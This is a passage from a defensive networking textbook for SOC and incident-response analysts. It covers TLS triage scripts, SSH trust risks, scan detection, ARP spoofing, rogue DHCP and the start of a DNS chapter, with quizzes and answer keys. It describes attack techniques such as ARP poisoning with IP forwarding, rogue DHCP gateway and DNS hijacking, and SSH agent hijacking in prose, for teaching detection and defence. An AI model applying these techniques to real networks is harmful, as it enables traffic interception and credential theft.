# Computer Networking — Volume 4: SOC Blue Team, Forensics & Web/TLS Defence (Ch 63–82)

*Curated strictly for SOC Analyst (L1/L2) and Incident Response (IR) operations.*

---

# Chapter 63: SOC Network Scripting and Management-Plane Auditing

Modules 75–77 (SOC/IR Filtered)  |  Index topics P4-001 to P4-031

### Chapter Overview

During high-urgency incidents, SOC and IR analysts write quick Python socket/TLS scripts to verify rogue listeners, fetch suspicious X.509 certificates safely without a browser, and audit network device management planes (**RESTCONF/NETCONF** APIs, **SSH keys**, **Paramiko/Netmiko** logs). Equally important: knowing the attack surface of network automation itself (unpinned SSH host keys, **SSH agent forwarding hijacking**, leaked API tokens, and unauthorized configuration drift).

After this chapter you will be able to:

- Use Python `socket` and `ssl` safely for non-blocking port/banner checks, hostname verification, and TLS certificate metadata extraction.
- Distinguish **management plane** vs **control plane** vs **data plane** and inspect `RESTCONF`/`NETCONF` (`YANG` XML/JSON) API audit logs for unauthorized changes.
- Audit SSH trust chains (`authorized_keys`, `known_hosts` fingerprints) and explain **SSH agent forwarding** & `AutoAddPolicy` risks.
- Detect **configuration drift**, exposed secrets in automation logs, and rogue `Paramiko`/`Netmiko` automated attacks.

Prerequisites: Chapters 27 (SSH/RDP), 59 (Sockets), and Python Security Basics.

---

## 63.1 Python Sockets & Safe TLS Inspection for SOC Triage (P4-001 to P4-011)

Instead of opening a malicious HTTPS C2 server in Chrome, analysts inspect TLS certificates, banners, and open sockets programmatically with strict **timeouts** (`settimeout(3.0)`) and **certificate validation**.

```python
import socket, ssl

def inspect_tls_endpoint(host: str, port: int = 443) -> dict:
    """Safely connect with timeout and inspect peer TLS cert metadata."""
    ctx = ssl.create_default_context()          # Validates CA chain & hostname by default
    with socket.create_connection((host, port), timeout=3.0) as sock:
        with ctx.wrap_socket(sock, server_hostname=host) as ssock:
            cert = ssock.getpeercert()
            return {
                "cipher": ssock.cipher(),
                "version": ssock.version(),
                "subject": dict(x[0] for x in cert.get("subject", [])),
                "issuer": dict(x[0] for x in cert.get("issuer", [])),
                "notAfter": cert.get("notAfter"),
            }
```

### Critical Socket & Framing Pitfalls in Triage Scripts
- **Always set timeouts (`settimeout`):** Without a timeout, a `connect()` or `recv()` against a firewalled/tarpitted attacker IP hangs your enrichment script forever.
- **TCP is a Byte Stream, not Messages:** One `send()` of 4 KB might require multiple `recv(4096)` loops—and partial headers/framing bugs cause parsers to miss indicators.
- **`sendall()` vs `send()`:** Always use `sendall()` so large payloads aren't silently truncated when kernel send buffers fill.
- **Certificate Validation (`verify_mode`):** Never disable `ssl.CERT_REQUIRED` or `check_hostname` in production SIEM/SOAR integrations unless explicitly inspecting an untrusted malware C2 cert inside an isolated sandbox.

> **SAMJHO (Hinglish)**
> Browser mein attacker ka C2 link kholne ke bajay Python `socket` + `ssl` se 3-second timeout ke saath TLS certificate, issuer aur cipher check karna SOC ke liye bilkul safe aur fast tarika hai! Bas hamesha `settimeout()` lagana mat bhoolna warna firewalled IP par script latak jayegi.

---

## 63.2 Management-Plane Security: RESTCONF, NETCONF & Config Drift (P4-012 to P4-021, P4-032)

Network infrastructure separates traffic into three planes:
- **Data Plane:** Forwards user packets (interfaces, ASICs).
- **Control Plane:** Builds routing/MAC tables (OSPF, BGP, ARP).
- **Management Plane:** Configures and monitors the device (**SSH**, **SNMP**, **NETCONF** TCP `830`, **RESTCONF** HTTPS `443`).

### Securing & Auditing Device APIs

| Protocol | Transport & Encoding | SOC / IR Audit Focus |
| :--- | :--- | :--- |
| **NETCONF** | SSH (`TCP 830`) + **XML RPC** (`running` vs `candidate` datastores) | Audit `edit-config`, `commit`, and `confirmed-commit` logs for unauthorized ACL/route additions |
| **RESTCONF** | HTTPS (`TCP 443`) + **JSON/XML** (`application/yang-data+json`) | Monitor HTTP `POST/PUT/PATCH/DELETE` against `/restconf/data/...` for off-hours config edits |
| **Configuration Drift** | Running config differs from golden Git/Ansible baseline | Sudden static route, span mirror, or SNMP community drift signals **router/firewall compromise**! |

---

## 63.3 SSH Trust Risks: `AutoAddPolicy`, `authorized_keys` & Agent Forwarding (P4-022 to P4-031)

Automated scripts (`Paramiko`, `Netmiko`, `Ansible`) and admins rely on SSH (`TCP 22`). Attackers routinely exploit three SSH automation weaknesses:

1. **Paramiko `AutoAddPolicy()` MITM Risk:**
   - Using `client.set_missing_host_key_policy(paramiko.AutoAddPolicy())` blindly accepts *any* unknown SSH host key without verifying `known_hosts`! An on-path attacker intercepts automated admin logins and steals router passwords.
   - *Fix:* Enforce **`RejectPolicy()`** with pinned host keys in `known_hosts` and alert immediately on host-key mismatch.
2. **SSH Agent Forwarding Hijacking (`ssh -A`):**
   - If an admin uses `ssh -A` from their laptop into Jumpbox A and then onward, anyone with root/UID compromise on Jumpbox A can access the forwarded `SSH_AUTH_SOCK` socket and authenticate to production servers **as the admin—without ever copying the private key**!
   - *Fix:* Disable `AllowAgentForwarding` on jumpboxes; use `ProxyJump` (`ssh -J`) instead.
3. **Persistence via `~/.ssh/authorized_keys` & Secrets Leakage:**
   - Attackers drop rogue public keys into `/root/.ssh/authorized_keys` for silent backdoor access. Always inspect `authorized_keys` modification times (`stat`), SSH key fingerprints in `/var/log/auth.log` (`Accepted publickey for root ... SHA256:...`), and scan automation repos/logs (`no_log: true`) so SSH keys and API tokens are never printed in plaintext logs!

```bash
# Audit recent SSH key logins & unauthorized authorized_keys changes on Linux
sudo grep "Accepted publickey" /var/log/auth.log | tail -n 15
sudo find /home /root -name "authorized_keys" -exec ls -la {} + -exec cat {} +
```

---

## Lab 63.1: Python Socket Banner/Cert Triage & SSH Audit

```bash
# 1. Verify SSH host key fingerprint before connecting (never accept blindly!)
ssh-keygen -lf /etc/ssh/ssh_host_ed25519_key.pub

# 2. Quick Python one-liner to check TLS cert expiration & Issuer without browser execution
python3 -c "import ssl,socket; c=ssl.create_default_context(); s=c.wrap_socket(socket.create_connection(('example.com',443),timeout=3),server_hostname='example.com'); print(s.version(), s.cipher(), s.getpeercert()['issuer'])"
```

---

## Common Mistakes

1. Leaving `paramiko.AutoAddPolicy()` in production SOC/automation scripts, enabling silent SSH MITM credential theft.
2. Using `ssh -A` (Agent Forwarding) onto untrusted or multi-user servers instead of `ProxyJump` (`-J`).
3. Monitoring only failed SSH logins (`4625` / `Failed password`) while ignoring **unexpected `Accepted publickey`** events from unusual fingerprints or `authorized_keys` tampering.

---

## Chapter 63 Summary

- Python `socket` + `ssl` triage scripts require strict timeouts (`settimeout`), `sendall()`, and verified CA/hostname checks.
- Audit the **Management Plane** (`NETCONF` TCP 830, `RESTCONF` HTTPS, SSH) continuously for **configuration drift** against golden baselines.
- Reject `AutoAddPolicy()`, replace `ssh -A` agent forwarding with `ProxyJump (-J)`, audit `authorized_keys`, and correlate SSH `SHA256` key fingerprints in `/var/log/auth.log`.

> **SAMJHO (Hinglish)**
> SSH automation aur Management Plane mein 3 bade security traps yaad rakho: (1) Paramiko mein **`AutoAddPolicy()`** MITM ko open invite deta hai (`RejectPolicy` use karo), (2) **`ssh -A` (Agent Forwarding)** jumpbox par compromised root ko tumhari key borrow karne deta hai (`ssh -J ProxyJump` use karo), aur (3) `/root/.ssh/authorized_keys` attacker ki sabse favourite Linux persistence jagah hai!

---

## Chapter 63 Questions

### Section A: Multiple Choice
1. Why is `ssh -A` (Agent Forwarding) dangerous when logging into a compromised intermediate jump host?
   A. It turns off TLS encryption
   B. A privileged attacker on the jump host can hijack your forwarded `SSH_AUTH_SOCK` socket to log into downstream servers as you
   C. It logs your passphrase in `/etc/passwd`
   D. It opens UDP port 22
2. What vulnerability does `paramiko.AutoAddPolicy()` introduce in network automation scripts?
   A. Buffer overflow
   B. Blindly trusts any unknown server SSH host key, permitting MITM credential interception
   C. Disables TCP three-way handshake
   D. Forces SNMPv1 fallback
3. Which standard TCP port and encoding does **NETCONF** normally use?
   A. UDP 161, ASN.1
   B. TCP 830 over SSH, XML-RPC (`YANG` model)
   C. TCP 4789, Binary VXLAN
   D. TCP 23, Telnet ASCII

### Section B: Short Answer
1. What is "Configuration Drift" in the context of network security monitoring?
2. Why must every `socket.create_connection()` or `socket.socket()` call in a SOC enrichment script set an explicit `timeout`?

### Section C: Scenario
1. Your SIEM shows `Accepted publickey for root from 10.5.1.99` at 02:14 UTC (`SHA256:9xK...`). The admin team says nobody logged in at that hour and password auth is disabled. Explain what happened and how to verify which key was used.

### Section D: Practical
1. Write a Linux command to locate every `authorized_keys` file under `/home` and `/root` and print their modification timestamps (`ls -la`) alongside contents.

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) Unplanned divergence between a device's live `running` configuration and the approved version-controlled golden baseline—often indicating manual emergency edits or an attacker adding rogue ACLs/routes/SPANs. (2) Without a timeout, firewalled/tarpitted external targets block the script indefinitely on `connect()`/`recv()`, stalling alert pipelines.
- **Section C:** Either an unauthorized public key was injected into `/root/.ssh/authorized_keys` for persistence, or someone stole an authorized private key/hijacked an SSH agent. Match the `SHA256:9xK...` fingerprint in `auth.log` against `ssh-keygen -lf ~/.ssh/authorized_keys` to identify the exact key line, remove it, and investigate `auditd`/cron/web logs around the `authorized_keys` mtime.
- **Section D:** `sudo find /home /root -name "authorized_keys" -exec ls -la {} + -exec cat {} +`

---

# Chapter 64: Reconnaissance and Scanning Detection

Module 79  |  Index topics P4-042 to P4-051

### Chapter Overview

Before launching exploits or moving laterally, attackers map live hosts, open ports, running services, and OS versions. Whether an intruder uses `nmap`, `masscan`, `arp-scan`, or native OS scripts, reconnaissance leaves distinct signatures across firewall `DENY` logs, NetFlow records, ARP neighbor tables, and IDS alerts. Recognizing horizontal, vertical, and distributed scan patterns helps SOC teams catch intruders *early* in the kill chain—before initial compromise turns into ransomware.

After this chapter you will be able to:

- Differentiate **passive reconnaissance** (OSINT, DNS/CT logs, Shodan) from **active reconnaissance** (ICMP, ARP, TCP/UDP scans).
- Classify scan geometries: **Vertical scan** (many ports on 1 host), **Horizontal scan** (1 port across many hosts), and **Distributed / Slow scans**.
- Identify packet signatures of Connect, SYN, ACK, FIN/NULL/Xmas, Idle, UDP, and banner/OS fingerprinting probes.
- Understand why middleboxes/NAT/proxies distort OS stack fingerprints (`TTL`, TCP window, options).
- Detect recon in SIEM/IDS logs, tune noise from authorized vulnerability scanners, and enforce safe authorized test hygiene.

Prerequisites: Chapters 60 (Packet Capture) and 61 (Nmap & Telemetry).

---

## 64.1 Recon Geometries & Active vs Passive Footprinting (P4-042 to P4-045)

| Scan Geometry | Pattern Example | Typical Attacker Goal |
| :--- | :--- | :--- |
| **Vertical Scan** | `10.10.1.50` probes `10.10.2.10` on **1,000 ports** (`21..3389`) | Full attack-surface enumeration of a high-value server |
| **Horizontal Sweep** | `10.10.1.50` probes port **`445` (SMB)** across `10.10.0.0/16` | **Worm propagation or Lateral Movement** hunting exposed SMB/RDP/SSH! |
| **Block / Matrix Scan** | Multiple IPs probing multiple ports across subnets | Broad internal compromise discovery |
| **Distributed / Low-and-Slow** | 50 bot IPs each probe 1 port per minute (`-T0`/`-T1`) | Evades simple single-IP per-second firewall thresholds |

- **Passive Recon (Zero Packets Sent to Target):** Querying Shodan/Censys, Certificate Transparency logs (`crt.sh`), passive DNS, BGP looking glasses, and leaked GitHub configs. Leaves **zero firewall logs**—defenders detect exposure only via external Attack Surface Management (ASM).
- **Host Discovery Methods:** Ping sweeps (`ICMP Echo`), local segment **ARP sweeps** (`arp-scan`), **TCP SYN/ACK pings** (`port 80/443`) to bypass blocked ICMP, and reverse DNS (`PTR`) enumeration across an entire `/24`.

> **SAMJHO (Hinglish)**
> SOC interview ka classic sawaal: **Vertical scan vs Horizontal scan!** Vertical = ek hi target par 1,000 ports check karna; Horizontal = poori subnet (500 machines) par sirf ek port (jaise `445` SMB ya `3389` RDP) dhoondhna! Horizontal sweep internal network mein dikhe to turant alert ho jao — aksar ye lateral movement ya ransomware worm ki shuruwat hoti hai!

---

## 64.2 TCP/UDP/OS Fingerprinting Packet Signatures (P4-046 to P4-050)

| Probe Type | Wire Signature | SOC Detection Clue |
| :--- | :--- | :--- |
| **SYN Scan (`-sS`)** | High rate of `SYN` -> receives `SYN-ACK` -> replies **`RST`** (or no reply `filtered`) | High `SYN`-to-`completed-data` ratio; Zeek **`S0` / `REJ`** flood in `conn.log`! |
| **ACK Scan (`-sA`)** | Unsolicited `ACK` without prior `SYN` (mapping firewall rules!) | Drops as `INVALID` state on stateful firewalls; generates firewall `DROP` burst |
| **FIN / NULL / Xmas** | Abnormal flags (`FIN`, `0x00`, or `FIN+PSH+URG`) | Instant IDS signature match (`Suricata ET SCAN`) + firewall `INVALID` drop |
| **Idle (Zombie) Scan** | Spoofed IP `SYN` exploiting predictable IPID increments on an idle third-party host | Rare; requires legacy predictable IPID OS; spotted via spoofed `SYN` from zombie |
| **Service & OS Fingerprint** | Sending malformed probes / HTTP `OPTIONS` / TLS ClientHello / checking **TTL (`64` Linux, `128` Windows)** & TCP Window Size | Rapid sequence of multi-protocol banners (`SSH`, `HTTP`, `SMB`) from same source IP within milliseconds |

### Middlebox & NAT Distortion Caveat
Firewalls, load balancers, and reverse proxies **normalize TTLs, rewrite TCP window scaling, and suppress banners**. Always note when OS detection (`-O`) or service guesses are hitting a proxy/load balancer rather than the actual origin OS!

---

## 64.3 Detecting Recon & Filtering Authorized Vulnerability Scanners (P4-051)

1. **Authorized Scanner Allow-Listing Trap:** Never blindly whitelist an entire IP forever unless tied to a **change ticket / maintenance window** and scanner schedule! If an attacker compromises your Nessus/Qualys scanner box, an unconditional allow-list lets them scan silently!
2. **Correlation Signals for True Malicious Scans:**
   - Single workstation IP contacting `> 20` unique internal IPs on `445/3389/22/5985` within 60 seconds (**fan-out spike**).
   - High count of **`S0`** (no reply) + **`REJ`** (RST rejected) states in Zeek `conn.log` or **`DENY`** entries in firewall logs.
   - Sequential reverse-DNS `PTR` sweep (`10.0.1.1.in-addr.arpa`, `.2`, `.3`...) hitting internal DNS resolver logs.

```bash
# Detect horizontal SMB (445) / RDP (3389) sweeps in a PCAP via tshark
tshark -r internal.pcap -Y "tcp.flags.syn == 1 && tcp.flags.ack == 0 && (tcp.dstport == 445 || tcp.dstport == 3389)" \
  -T fields -e ip.src -e ip.dst | sort -u | awk '{c[$1]++} END {for (ip in c) if (c[ip]>10) print c[ip], ip}' | sort -nr
```

---

## Lab 64.1: Catch Horizontal vs Vertical Scans in PCAP & Logs

```bash
# 1. Vertical scan detector: source -> single destination hitting many unique ports
tshark -r scan.pcap -Y "tcp.flags.syn == 1 && tcp.flags.ack == 0" -T fields -e ip.src -e ip.dst -e tcp.dstport \
  | sort -u | awk '{k=$1" -> "$2; c[k]++} END {for (k in c) if (c[k]>20) print c[k], k}' | sort -nr

# 2. Identify FIN/NULL/Xmas stealth scan flags immediately
tshark -r scan.pcap -Y "tcp.flags == 0x00 || tcp.flags == 0x01 || tcp.flags == 0x29" -T fields -e frame.time -e ip.src -e ip.dst -e tcp.dstport -e tcp.flags.str
```

---

## Common Mistakes

1. Permanently suppressing all alerts from the corporate Nessus/Qualys IP without correlating against scheduled scan windows or checking for lateral movement beyond authorized scope.
2. Relying solely on ICMP Ping Echo logs to spot discovery — attackers routinely use `-Pn` (skip ping) and TCP port 80/443 `SYN` pings or local `ARP` sweeps.
3. Ignoring sequential `PTR` reverse-DNS sweeps in DNS logs (`10.20.1.1..254`), which often reveal quiet internal mapping before a single TCP port is touched.

---

## Chapter 64 Summary

- Recon splits into **Vertical** (many ports, 1 host), **Horizontal** (1 port, many hosts — classic lateral/worm behavior), and **Distributed/Slow** scans.
- SYN scans (`-sS`), FIN/NULL/Xmas flags (`0x00`, `0x01`, `0x29`), and unsolicited `ACK` probes (`-sA`) generate unmistakable firewall `INVALID`/`DENY` and Zeek `S0`/`REJ` signatures.
- Detect internal recon via **unique-destination fan-out**, sequential `PTR` sweeps, and `FAILED` ARP neighbor spikes, while bounding authorized scanner exceptions to approved windows.

> **SAMJHO (Hinglish)**
> Recon detection ka simple logic: **Ek IP se 20+ alag machines ke port 445/3389/22 par `SYN` aur `S0`/`REJ` ya `DENY` spikes = Horizontal Sweep (danger!)**; aur **ek IP se ek hi server ke 100+ alag ports par `SYN` = Vertical Scan!** Aur DNS logs mein sequential `PTR` lookup dekhna mat bhoolna — smart attackers bina port scan kiye DNS se network map nikal lete hain!

---

## Chapter 64 Questions

### Section A: Multiple Choice
1. Workstation `10.40.2.88` sends TCP `SYN` packets to port `445` on 120 different internal hosts within 15 seconds. What type of scan is this?
   A. Vertical scan
   B. Horizontal sweep
   C. Idle zombie scan
   D. Passive OSINT
2. Which TCP flag combination (`tcp.flags == 0x29`, `FIN+PSH+URG`) is characteristic of an Nmap **Xmas scan**?
   A. `SYN+ACK`
   B. `FIN+PSH+URG`
   C. `RST+ACK`
   D. `ACK` only
3. Why might Nmap OS detection (`-O`) misidentify a backend Linux server behind a cloud WAF or reverse proxy?
   A. WAFs encrypt ICMP Echo requests
   B. The proxy terminates TCP and alters TTL, TCP window size, and TCP options seen by the scanner
   C. Linux uses TTL 255
   D. Nmap `-O` only checks UDP

### Section B: Short Answer
1. Why is an unconditional, permanent SIEM whitelist for the corporate vulnerability scanner IP risky?
2. How does an attacker perform host discovery when firewalls block ICMP Echo (`ping`)?

### Section C: Scenario
1. At 01:40 UTC, internal host `10.12.8.19` performs 254 sequential reverse-DNS `PTR` lookups for `10.12.9.1` through `10.12.9.254` without sending any port 445/3389 packets yet. Should SOC triage this? Why?

### Section D: Practical
1. Write a `tshark` filter to catch FIN (`0x01`), NULL (`0x00`), and Xmas (`0x29`) TCP scan packets in `lan.pcap`.

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) If an attacker compromises the scanner host, an unconditional whitelist blinds SOC to unauthorized recon or exploitation originating from that machine. (2) Using ARP discovery on the local LAN, TCP SYN/ACK pings to ports 80/443, UDP probes, or reverse DNS `PTR` enumeration.
- **Section C:** **Yes!** Sequential `PTR` sweeps (`1..254`) are classic quiet internal reconnaissance (`T1018` Remote System Discovery) mapping server names like `dc01`, `backup`, `sql` before targeted lateral movement. Investigate the owning process/user on `10.12.8.19`.
- **Section D:** `tshark -r lan.pcap -Y "tcp.flags == 0x00 || tcp.flags == 0x01 || tcp.flags == 0x29"`

---

# Chapter 65: Layer 2 Attacks and Defense (ARP Spoofing, Rogue DHCP and Starvation)

Module 80  |  Index topics P4-052 to P4-061

### Chapter Overview

Before packets ever reach a firewall or IDS at the perimeter, Layer 2 LAN protocols (**ARP** and **DHCP**) control local traffic delivery. Because ARP is stateless and trusts any unsolicited reply, and DHCP trusts whichever server responds fastest, a single compromised laptop on an office VLAN can launch **ARP Cache Poisoning** (on-path MITM) or stand up a **Rogue DHCP Server** handing out its own IP as the malicious Default Gateway (`Option 3`) and DNS Server (`Option 6`).

After this chapter you will be able to:

- Trace **ARP poisoning** (unsolicited / forged ARP replies, gratuitous ARP abuse, gateway & victim dual-impersonation).
- Identify the real-world **impact and limits of ARP spoofing** (same-LAN scope, TLS cert errors vs plaintext HTTP/SMB downgrade, IPv6 uses NDP instead).
- Detect ARP poisoning via PCAP filters, switch CAM/DAI logs, duplicate IP alerts, and gateway MAC baselines.
- Explain **Rogue DHCP Server** attacks (`Option 3` router, `Option 6` DNS, `Option 252` WPAD) and **DHCP Starvation** (randomized MAC lease exhaustion).
- Configure and validate enterprise Layer 2 defenses: **DHCP Snooping (Trusted Uplinks + Binding Table)**, **Dynamic ARP Inspection (DAI)**, Port Security, and 802.1X.

Prerequisites: Chapters 12 (ARP/ICMP), 22 (DHCP), and 51 (FHRP Virtual MACs).

---

## 65.1 ARP Spoofing Mechanics, Limits & Detection (P4-052 to P4-056)

Normal ARP resolves IPv4 -> MAC (`Who has 10.0.1.1? Tell 10.0.1.50`). Because ARP has **no authentication** and updates caches even on **unsolicited ARP replies** (`Opcode 2`), an attacker runs `arpspoof` / `ettercap` / `bettercap`:
- Tells Victim (`10.0.1.50`): *"10.0.1.1 (Gateway) is at `<Attacker_MAC>`"*
- Tells Gateway (`10.0.1.1`): *"10.0.1.50 (Victim) is at `<Attacker_MAC>`"*
- Enables IP forwarding (`sysctl net.ipv4.ip_forward=1`) so packets flow stealthily through the attacker's NIC (**Man-in-the-Middle**)! (If forwarding is forgotten, the victim experiences immediate Denial of Service!)

### Crucial Technical Limitations (Interview Favorites)
1. **Same-LAN / Same-Broadcast-Domain Only:** ARP is Layer 2 and does not cross routers.
2. **Does NOT Break Proper TLS Validation:** Even if an attacker intercepts HTTPS via ARP spoofing, the victim browser flags a **certificate mismatch / untrusted CA** unless SSL-stripping catches an initial plaintext HTTP redirect (stopped by **HSTS**!).
3. **IPv6 Uses NDP, Not ARP:** On IPv6 subnets, attackers perform **Neighbor Discovery / Rogue Router Advertisement (RA) spoofing** instead (defended by **RA Guard**).

### Detecting ARP Poisoning in SOC & Switch Telemetry
- **High Volume of Unsolicited / Gratuitous ARP Replies (`arp.opcode == 2`)** at regular 1–2 second intervals (poisoning tools continuously refresh victim ARP caches before aging timers expire).
- **Gateway IP-to-MAC Mismatch:** Comparing live `arp -a` / `ip neigh` against baseline gateway MAC (remember Chapter 51: distinguish real attacker MACs from known VRRP/HSRP virtual MACs!).
- **Duplicate IP Warnings & Switch `DAI` Drops:** Cisco/enterprise switches running DAI log `%SW_DAI-4-DHCP_SNOOPING_DENY` when an untrusted port sends an ARP packet violating the IP-to-MAC binding database.

```bash
# Detect ARP spoofing / duplicate IP-to-MAC claims in Wireshark / tshark
tshark -r lan.pcap -Y "arp.duplicate-address-detected || arp.duplicate-address-frame" -T fields -e frame.time -e eth.src -e arp.src.proto_ipv4 -e arp.src.hw_mac

# Inspect rapid ARP reply bursts (arpspoof typically sends replies every 1-2s!)
tshark -r lan.pcap -Y "arp.opcode == 2" -T fields -e frame.time -e eth.src -e arp.src.proto_ipv4 -e arp.dst.proto_ipv4 | head -n 25
```

> **SAMJHO (Hinglish)**
> ARP Spoofing mein attacker har 1-2 second mein unsolicited ARP Reply (`opcode == 2`) bhejta rehta hai taaki victim aur gateway dono ka ARP cache poisoned rahe! Agar attacker `ip_forward=1` on karna bhool jaye to MITM ke bajay victim ka internet band (DoS) ho jaata hai. Aur yaad rakhna: **ARP spoofing sirf same VLAN/LAN par kaam karta hai, aur proper HTTPS/HSTS ko bina cert warning ke nahi tod sakta!**

---

## 65.2 Rogue DHCP & DHCP Starvation Attacks (P4-057 to P4-060)

DHCP uses UDP ports `67` (server) and `68` (client) across the **DORA** sequence (`Discover -> Offer -> Request -> Ack`).

1. **DHCP Starvation (Pool Exhaustion):**
   - Attacker floods `DHCP Discover` packets with thousands of **randomized client MAC addresses** (`chaddr`)—exhausting the legitimate DHCP server's IP pool so real employees get `169.254.x.x` (APIPA) and lose connectivity!
   - *Follow-up Attack:* Once the legitimate DHCP pool is empty, the attacker launches a **Rogue DHCP Server** to answer new victims unhindered.
2. **Rogue DHCP Server Attack (`Offer` Race):**
   - Attacker replies faster than the real DHCP server with `DHCP Offer` carrying:
     - **Option 3 (Default Gateway):** Attacker's IP -> intercepts all off-subnet traffic!
     - **Option 6 (DNS Server):** Attacker's IP -> hijacks all domain lookups to phishing/C2!
     - **Option 252 (WPAD):** Attacker's malicious `wpad.dat` proxy -> captures NTLM hashes via Responder!

---

## 65.3 Enterprise Layer 2 Defences & IR Playbook (P4-056, P4-060, P4-061)

| Control | How It Stops L2 Attacks |
| :--- | :--- |
| **DHCP Snooping** | Switch marks uplink to real DHCP server **`Trusted`** and all user access ports **`Untrusted`**. Drops rogue `DHCP Offer`/`Ack` from user ports and builds the **DHCP Snooping Binding Table** (`MAC + IP + VLAN + Port`). |
| **Dynamic ARP Inspection (DAI)** | Checks every ARP packet on untrusted ports against the **DHCP Snooping Binding Table** (or static ARP ACLs). Forged ARP replies are dropped & logged immediately! |
| **Port Security (`max MACs`)** | Caps MAC addresses per switchport (e.g., max 2 MACs), shutting down **DHCP Starvation** / MAC-flooding tools instantly! |
| **802.1X NAC** | Authenticates device/user certificate before the switchport even opens access to the VLAN. |

### L2 Incident Response Playbook (P4-061)
1. Capture PCAP on the affected VLAN (`udp port 67 or arp`) — preserve evidence hash.
2. Inspect switch CAM table (`show mac address-table`) and DAI/DHCP snooping logs to locate the **exact physical switchport** sourcing the rogue MAC/ARP/Offer.
3. **Contain:** Shut down or isolate the suspicious switchport (`err-disable` / quarantine VLAN).
4. **Recover:** Clear poisoned ARP caches (`arp -d` / `ip neigh flush`), force client `ipconfig /release && ipconfig /renew` to purge rogue Option 3/6 leases, and verify clean gateway MAC mapping.

---

## Lab 65.1: Spot Rogue DHCP Offers & ARP Poisoning in PCAP

```bash
# 1. Inspect ALL DHCP Offers/Acks and extract Option 54 (Server ID), Option 3 (Router), Option 6 (DNS)
tshark -r rogue_dhcp.pcap -Y "dhcp.option.dhcp == 2 || dhcp.option.dhcp == 5" \
  -T fields -e frame.time -e eth.src -e ip.src -e dhcp.ip.your -e dhcp.option.dhcp_server_id -e dhcp.option.router -e dhcp.option.domain_name_server

# 2. Check DHCP Discover flood rate (DHCP Starvation indicator: unique client MACs!)
tshark -r rogue_dhcp.pcap -Y "dhcp.option.dhcp == 1" -T fields -e dhcp.hw.mac_addr | sort -u | wc -l
```

---

## Common Mistakes

1. Enabling **DAI (Dynamic ARP Inspection)** on a switch without first enabling **DHCP Snooping** (or static ARP ACLs for static-IP servers) — causing legitimate servers to get blocked!
2. Marking a user access port as `ip dhcp snooping trust`, completely neutralizing DHCP Snooping + DAI defense.
3. Forgetting to run `ipconfig /renew` on victims after disconnecting a rogue DHCP server — poisoned Option 3/6 leases remain active until lease expiry!

---

## Chapter 65 Summary

- ARP spoofing relies on unsolicited ARP replies (`opcode 2`), works only on the same VLAN, and triggers duplicate-IP/MAC flips in PCAPs and DAI logs.
- DHCP Starvation exhausts IP scopes via spoofed client MACs; Rogue DHCP hijacks traffic via **Option 3 (Gateway)**, **Option 6 (DNS)**, and **Option 252 (WPAD)**.
- **Port Security + DHCP Snooping + DAI + 802.1X** shut down L2 spoofing completely when user ports remain untrusted.

> **SAMJHO (Hinglish)**
> Layer 2 security ka golden trio rat lo — har networking + SOC interview mein puchha jaata hai:
> 1. **Port Security:** Fake MAC flooding / DHCP Starvation rokta hai.
> 2. **DHCP Snooping:** Access ports ko `Untrusted` mark karke Rogue DHCP Offer drop karta hai aur `MAC-IP-Port` ki **Binding Table** banata hai.
> 3. **DAI (Dynamic ARP Inspection):** Usi Binding Table se har ARP reply match karke ARP Spoofing drop karta hai!

---

## Chapter 65 Questions

### Section A: Multiple Choice
1. Which switch security feature creates the `MAC-IP-VLAN-Port` binding database that Dynamic ARP Inspection (DAI) relies on to validate ARP packets?
   A. Spanning Tree Protocol (STP)
   B. **DHCP Snooping**
   C. VRRP
   D. PortFast
2. In a Rogue DHCP attack, which two DHCP options allow the attacker to redirect a victim's default route and hijack domain name lookups?
   A. Options 1 and 51
   B. **Options 3 (Router/Gateway) and 6 (DNS Server)**
   C. Options 53 and 54
   D. Options 82 and 121
3. Why does enabling DAI without static ARP ACLs break a server configured with a manual static IP address?
   A. Static servers use IPv6
   B. The server never sends DHCP requests, so it has no entry in the DHCP Snooping binding table and DAI drops its ARP packets
   C. DAI blocks TCP port 443
   D. Static servers do not use MAC addresses

### Section B: Short Answer
1. Explain how **DHCP Starvation** prepares the ground for a **Rogue DHCP** attack.
2. What is the security risk if an attacker runs ARP spoofing against a user browsing a properly configured `HTTPS + HSTS` banking website?

### Section C: Scenario
1. Multiple users on VLAN 20 suddenly report TLS certificate warnings on internal sites, and `ipconfig /all` shows `DHCP Server: 10.20.0.214` and `DNS Server: 10.20.0.214` (normal server is `10.20.0.10`). Write the 4-step IR containment & recovery sequence.

### Section D: Practical
1. Write a `tshark` command to extract the DHCP Server ID (`Option 54`), Router (`Option 3`), and DNS (`Option 6`) from every DHCP Offer in `lan.pcap`.

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) Starvation floods `DHCP Discover` with thousands of random MACs to drain the legitimate server's pool so new clients can only accept leases from the attacker's rogue DHCP server. (2) The attacker intercepts packets, but **HSTS prevents SSL-stripping** and the browser rejects the attacker's forged certificate with a fatal warning.
- **Section C:** (1) Locate `10.20.0.214` / rogue MAC in switch CAM table and shut down (`err-disable`) that access port; (2) Preserve PCAP of UDP 67/68 + identify host owner; (3) Force all affected VLAN 20 hosts to run `ipconfig /release && ipconfig /renew` + flush ARP/DNS caches; (4) Enable DHCP Snooping (`trust` only uplink to `10.20.0.10`) + DAI + Port Security on VLAN 20.
- **Section D:** `tshark -r lan.pcap -Y "dhcp.option.dhcp == 2" -T fields -e eth.src -e dhcp.option.dhcp_server_id -e dhcp.option.router -e dhcp.option.domain_name_server`

---

# Chapter 66: DNS Attacks (Spoofing, Rebinding, Amplification) and IP Spoofing / uRPF

Module 81  |  Index topics P4-062 to P4-071

### Chapter Overview

DNS is the backbone of almost every network action—making it a prime target for **Cache Poisoning**, **DNS Rebinding**, **DDoS Amplification**, and **Covert Tunneling** (explored deeply in Chapter 71). At the IP layer beneath it, **IP Address Spoofing** breaks naive IP-based access control lists and fuels multi-gigabit UDP reflection floods. Defending and investigating these attacks requires understanding resolver trust boundaries (`DNSSEC`, bailiwick checks, source-port randomization) and edge anti-spoofing controls (**BCP 38** and **uRPF**).

After this chapter you will be able to:

- Explain DNS trust boundaries (stub -> recursive resolver -> authoritative server) and how **bailiwick checking**, **TXID + source port randomization**, and **DNSSEC** stop cache poisoning.
- Detect **DNS Rebinding** (short-TTL switching from public IP to `127.0.0.1`/`169.254.169.254`), typosquatting, homograph, and **Fast-Flux** domain abuse.
